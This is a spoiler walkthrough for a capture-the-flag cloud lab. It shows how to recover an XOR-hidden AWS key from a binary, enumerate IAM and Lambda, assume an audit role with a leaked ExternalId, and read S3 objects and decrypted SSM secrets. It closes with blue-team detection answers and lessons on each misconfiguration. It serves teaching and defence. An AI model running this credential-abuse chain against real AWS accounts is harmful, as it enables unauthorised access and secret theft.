# Full walkthrough (SPOILERS)

Names below use `<lab>` for the deployment prefix (for example `ctflab-a1b2c3`).
You'll find the real values in the Lambda's environment variables in Stage 2.

## Stage 1: Ghidra

1. `entry` → `__libc_start_main(main, ...)`. Rename `main`.
2. `main` checks `argv[1]` against `--version`, then calls a helper that
   XOR-decodes a 6-byte array and `strcmp`s it. Decoded, it's `--diag`.
3. The default path calls `sync_telemetry`, which runs the same 4-byte XOR
   decoder (`out[i] = in[i] ^ XK[i & 3]`) on three 20-byte arrays:
   the access key ID, secret half A, and secret half B. Then it `memcpy`s
   A followed by B.
4. Decode them with Ghidra's byte viewer, a script
   (`solutions/ghidra_scripts/RecoverUpdaterKey.py`), or the raw solver:

```bash
python3 -I solutions/extract_keys.py challenge/build/pk-updater
```

   The solver prints both orderings of the halves. The decompiler tells you
   which one is right (A then B). The wrong order fails with
   `SignatureDoesNotMatch`.

5. Flag 1: `./challenge/build/pk-updater --diag`, or read `build_tag`, which
   writes the flag one byte at a time in shuffled order.

All stages use `labctl` against the local mini-cloud (`make up`). The real
AWS CLI commands are identical in shape — swap `./labctl` for `aws` and point
at a real account.

## Stage 2: enumeration

```bash
./labctl configure --profile leaked          # paste the recovered key
./labctl --profile leaked sts get-caller-identity          # user is /svc/<lab>-svc-updater
./labctl --profile leaked iam list-user-policies
./labctl --profile leaked iam get-user-policy --policy-name updater-runtime
./labctl --profile leaked lambda list-functions
./labctl --profile leaked lambda get-function --function-name <lab>-telemetry-sync
#   -> Environment.Variables.BUILD_TAG = flag 2
./labctl --profile leaked lambda get-function-code --function-name <lab>-telemetry-sync
#   -> read the comments; note AUDIT_ROLE_ARN, AUDIT_EXTERNAL_ID, REPORT_BUCKET
```

## Stage 3: pivot

```bash
./labctl --profile leaked sts assume-role \
  --role-arn <AUDIT_ROLE_ARN> \
  --external-id <AUDIT_EXTERNAL_ID> \
  --role-session-name telemetry-sync-debug \
  --save-profile audit

./labctl --profile audit s3 ls s3://<REPORT_BUCKET>
./labctl --profile audit s3 cp s3://<REPORT_BUCKET>/reports/2026/q4/incident-notes.txt -
#   -> flag 3   (the leaked profile is denied here; only the role can read it)
```

## Stage 4: loot

```bash
./labctl --profile audit ssm describe-parameters
./labctl --profile audit ssm get-parameters-by-path --path /<lab>/ --with-decryption
#   -> /<lab>/breakglass/token = flag 4
```

## Blue team answers (how to get them)

| Q | Query |
|---|---|
| 1–3 | D1, or `jq-hunts.sh` section 1 |
| 4 | D2. A `GetFunction` event means the code URL was issued (the attacker read code, not just config). |
| 5 | D3. `requestParameters.roleSessionName` and `externalId` are both logged. |
| 6–8 | D4 (the join on `responseElements.credentials.accessKeyId`) |
| 9 | the gap from D1's first event to D5 |

`GetCallerIdentity` is typically the first call a leaked key makes — the
classic "who am I" of an attacker who just found credentials.

## Why each misconfiguration matters

- **Key in binary:** anything shipped is public. Use short-lived credentials
  issued at runtime.
- **Self-readable policy:** handy for operations, and a free map for an attacker.
  `iam:GetUserPolicy` on yourself is rarely needed by workloads.
- **Lambda env vars:** visible to anyone with `GetFunction` or
  `GetFunctionConfiguration`.
- **ExternalId as a shared secret:** it exists for the confused-deputy problem
  with third parties, not as a password between your own principals.
- **Decrypt via SSM:** SecureString only protects data at rest. IAM decides who
  can read it.
